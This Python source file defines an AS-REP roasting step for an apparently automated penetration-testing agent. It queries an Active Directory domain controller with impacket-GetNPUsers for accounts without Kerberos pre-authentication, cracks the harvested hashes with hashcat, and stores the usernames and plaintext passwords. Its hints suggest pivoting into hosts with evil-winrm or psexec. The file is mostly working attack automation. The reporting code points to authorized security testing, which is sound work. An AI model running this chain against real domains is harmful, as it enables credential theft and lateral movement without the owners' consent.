"""asreproast_cascade — hunt AD accounts with DONT_REQUIRE_PREAUTH set.

Pipeline:
  1. impacket-GetNPUsers <DOMAIN>/ -usersfile users.txt -no-pass -dc-ip <IP>
     → emits `$krb5asrep$` hashes for any account that doesn't enforce
       Kerberos pre-authentication. Pre-auth-bypass + hashcat mode 18200.
  2. Parse the output for the AS-REP hash lines + account names.
  3. Write each (account, hash) as a Credential, source="asreproasted".
  4. Write a Finding listing the AS-REP-vulnerable accounts (CWE-303 —
     incorrect implementation of authentication algorithm).
  5. If a wordlist is available, run `hashcat -m 18200` against the
     collected hashes and enrich any cracked Credential with its
     plaintext password.

Unlike Kerberoast, this attack is pre-auth (no creds needed) — only a
candidate username list is required. The cascade accepts a list either
as an inline string ('alice,bob,carol') or as a sandbox-side path
(usually written by ad_anonymous_enum_cascade's RID-brute step).

Args:
  target  — DC IP address.
  domain  — AD domain FQDN.
  users   — comma-separated usernames OR a path to a file inside the
            sandbox containing one username per line.
  wordlist — optional cracking wordlist; defaults to rockyou-mini.
"""
import re
import shlex
from dataclasses import dataclass
from typing import Final

from hellhound.agent.engine_steps import register_step
from hellhound.agent.engine_steps._context import StepContext
from hellhound.agent.engine_steps._finding import EvidenceError, validate_finding
from hellhound.agent.engine_steps._result import StepResult
from hellhound.vault.schema import CommandEvidence, Credential, Finding

_DEFAULT_WORDLIST: Final = "/tmp/hellhound/wordlists/rockyou-mini.txt"
_USERLIST_SANDBOX_PATH: Final = "/tmp/hellhound/asreproast.users"

# AS-REP hash format: $krb5asrep$23$<user>@<DOMAIN>:<crypto>$<crypto>
_ASREP_HASH_RE = re.compile(
    r"^\$krb5asrep\$\d+\$([^@]+)@([^:]+):[0-9a-f]+\$[0-9a-f]+",
    re.IGNORECASE,
)
# The hash itself contains a `:` (between user@DOMAIN and the first
# crypto block). Anchor the crack-line split on the trailing
# `$<hex>:<plaintext>` shape so we don't break at the wrong colon.
_HASHCAT_CRACK_RE = re.compile(r"^(\$krb5asrep\$.+\$[0-9a-f]+):(.+)$")


@dataclass(frozen=True)
class _ASReproasted:
    """One harvested (user, hash) pair, optionally cracked."""
    user: str
    domain: str
    hash: str
    password: str | None = None


def _parse_getnpusers(stdout: str) -> list[_ASReproasted]:
    """Extract AS-REP hashes from `impacket-GetNPUsers -no-pass` output."""
    out: list[_ASReproasted] = []
    for raw in stdout.splitlines():
        line = raw.strip()
        if not line.startswith("$krb5asrep$"):
            continue
        m = _ASREP_HASH_RE.match(line)
        if m is None:
            continue
        out.append(_ASReproasted(
            user=m.group(1), domain=m.group(2), hash=line,
        ))
    return out


def _parse_hashcat_show(stdout: str) -> dict[str, str]:
    """Parse `hashcat --show`-style output into {hash: plaintext}."""
    cracked: dict[str, str] = {}
    for raw in stdout.splitlines():
        line = raw.strip()
        m = _HASHCAT_CRACK_RE.match(line)
        if m is None:
            continue
        cracked[m.group(1)] = m.group(2)
    return cracked


def _normalise_users(users_arg: str) -> tuple[str, bool]:
    """Return (sandbox_path, is_path).

    - If the arg looks like a path inside the sandbox (starts with '/' or
      contains a path separator and doesn't look like a username list),
      pass it through as-is.
    - Otherwise treat as a comma-separated list of usernames — caller
      will write them into _USERLIST_SANDBOX_PATH.
    """
    text = users_arg.strip()
    if text.startswith("/"):
        return text, True
    return text, False


@register_step(
    name="asreproast_cascade",
    description=(
        "AS-REProast — query the DC for AS-REP responses against a list of "
        "candidate users without pre-authentication. Any user with "
        "DONT_REQUIRE_PREAUTH set yields a crackable hash. Pre-auth needed "
        "= none. Args: target (DC IP), domain (FQDN), users (comma-list or "
        "sandbox file path), wordlist (optional)."
    ),
    input_schema={
        "type": "object",
        "properties": {
            "target":   {"type": "string", "description": "DC IP address"},
            "domain":   {"type": "string", "description": "AD domain FQDN"},
            "users":    {
                "type": "string",
                "description": (
                    "Comma-separated usernames (e.g. 'alice,bob,carol') OR a "
                    "path to a file inside the sandbox with one user per line."
                ),
            },
            "wordlist": {"type": "string", "description": "Optional wordlist path"},
        },
        "required": ["target", "domain", "users"],
    },
    default_timeout_s=180,
)
def step_asreproast_cascade(ctx: StepContext) -> StepResult:
    target = str(ctx.args.get("target", "")).strip()
    domain = str(ctx.args.get("domain", "")).strip()
    users_raw = str(ctx.args.get("users", "")).strip()
    wordlist = str(ctx.args.get("wordlist") or _DEFAULT_WORDLIST).strip()
    if not target or not domain or not users_raw:
        return StepResult(
            passed=False,
            message="target, domain, users all required",
        )

    users_path, is_path = _normalise_users(users_raw)
    if not is_path:
        # Materialise the comma-list into a file inside the sandbox.
        names = [u.strip() for u in users_path.split(",") if u.strip()]
        if not names:
            return StepResult(
                passed=False,
                message="users list parsed to zero entries",
            )
        seed = "\n".join(names) + "\n"
        ctx.exec(
            f"printf %s {shlex.quote(seed)} > "
            f"{shlex.quote(_USERLIST_SANDBOX_PATH)} && wc -l "
            f"{shlex.quote(_USERLIST_SANDBOX_PATH)}",
            timeout=15,
        )
        users_path = _USERLIST_SANDBOX_PATH

    # M1 — GetNPUsers with -no-pass against the user file.
    request_cmd = (
        f"impacket-GetNPUsers {shlex.quote(domain)}/ "
        f"-usersfile {shlex.quote(users_path)} -no-pass "
        f"-dc-ip {shlex.quote(target)} 2>&1"
    )
    request_out = ctx.exec(request_cmd, timeout=120).stdout or ""
    roasted = _parse_getnpusers(request_out)

    if not roasted:
        return StepResult(
            passed=False,
            message=(
                "asreproast: 0 AS-REP hashes harvested. None of the supplied "
                "users have DONT_REQUIRE_PREAUTH set, or the DC is filtering."
            ),
            next_hint=(
                "If you have valid creds, switch to kerberoast_cascade for "
                "SPN-enabled accounts instead."
            ),
        )

    # M2 — best-effort hashcat crack.
    hashfile_path = "/tmp/hellhound/asreproast.hashes"
    hashfile_seed = "\n".join(r.hash for r in roasted) + "\n"
    ctx.exec(
        f"printf %s {shlex.quote(hashfile_seed)} > "
        f"{shlex.quote(hashfile_path)}",
        timeout=15,
    )
    crack_cmd = (
        f"hashcat -m 18200 -a 0 --quiet --potfile-disable "
        f"{shlex.quote(hashfile_path)} {shlex.quote(wordlist)} "
        f"--runtime 60 2>&1 | tail -50"
    )
    crack_out = ctx.exec(crack_cmd, timeout=90).stdout or ""
    cracked = _parse_hashcat_show(crack_out)

    enriched = [
        _ASReproasted(
            user=r.user, domain=r.domain, hash=r.hash,
            password=cracked.get(r.hash),
        )
        for r in roasted
    ]

    finding_id = ctx.vault.next_finding_id()
    cracked_count = sum(1 for r in enriched if r.password)
    # The real proof is the AS-REP attack: a Kerberos/AD result, not an HTTP
    # response — so confirmation rides a CommandEvidence carrying the actual
    # GetNPUsers stdout (the `$krb5asrep$` hash lines), truncated, not a
    # hand-written summary.
    try:
        finding = validate_finding(Finding(
            id=finding_id,
            title=f"AS-REProast: {len(enriched)} preauth-disabled user(s) on {domain}",
            host=target, port=88,
            cvss=8.1,
            cwe="CWE-303",
            cvss_vector="AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L",
            status="confirmed",
            evidence=[CommandEvidence(
                cmd=request_cmd,
                output_excerpt=request_out.strip()[:200],
            )],
        ))
    except EvidenceError as exc:
        return StepResult(
            passed=False,
            message=(
                f"asreproast: harvested {len(enriched)} AS-REP hash(es) but "
                f"could not write a confirmed finding — {exc}"
            ),
        )
    body_lines = [
        f"# {finding.title}",
        "",
        f"{len(enriched)} domain users have DONT_REQUIRE_PREAUTH and yielded "
        f"AS-REP hashes without authentication. {cracked_count} cracked "
        f"offline against the bundled wordlist.",
        "",
        "## Users",
        "",
    ]
    for r in enriched:
        flag = f" → **{r.password}**" if r.password else " (uncracked)"
        body_lines.append(f"- `{r.user}@{r.domain}`{flag}")
    body_lines.extend([
        "",
        "## Next steps",
        "",
        "- For uncracked hashes: bigger wordlist + rules offline (hashcat -m 18200).",
        "- For cracked accounts: try `evil-winrm` or `psexec.py`.",
        "",
    ])
    ctx.vault.write_note(
        path=f"findings/{finding_id}-asreproast-{domain.lower()}.md",
        model=finding,
        body="\n".join(body_lines),
    )

    for r in enriched:
        cred = Credential(
            host=target, service="kerberos", port=88,
            username=f"{r.user}@{r.domain}",
            password=r.password,
            hash=r.hash,
            source="asreproasted",
            verified=False,
        )
        slug = re.sub(r"[^a-z0-9]+", "-", r.user.lower()).strip("-")
        ctx.vault.write_note(
            path=f"creds/{slug}-asreproasted.md",
            model=cred,
            body=(
                f"# AS-REProasted credential — {r.user}@{r.domain}\n\n"
                + (f"Cleartext: `{r.password}`\n" if r.password else "Hash uncracked.\n")
                + f"\nHash:\n\n```\n{r.hash}\n```\n"
            ),
        )

    next_hint = (
        f"Pivot via `evil-winrm -i {target} -u <user> -p '<cracked-pw>'`."
        if cracked_count
        else f"Take the {len(enriched)} AS-REP hashes off-box for offline "
        "cracking with a larger wordlist."
    )
    return StepResult(
        passed=True,
        finding_id=finding_id,
        message=f"{len(enriched)} users roasted, {cracked_count} cracked",
        next_hint=next_hint,
    )
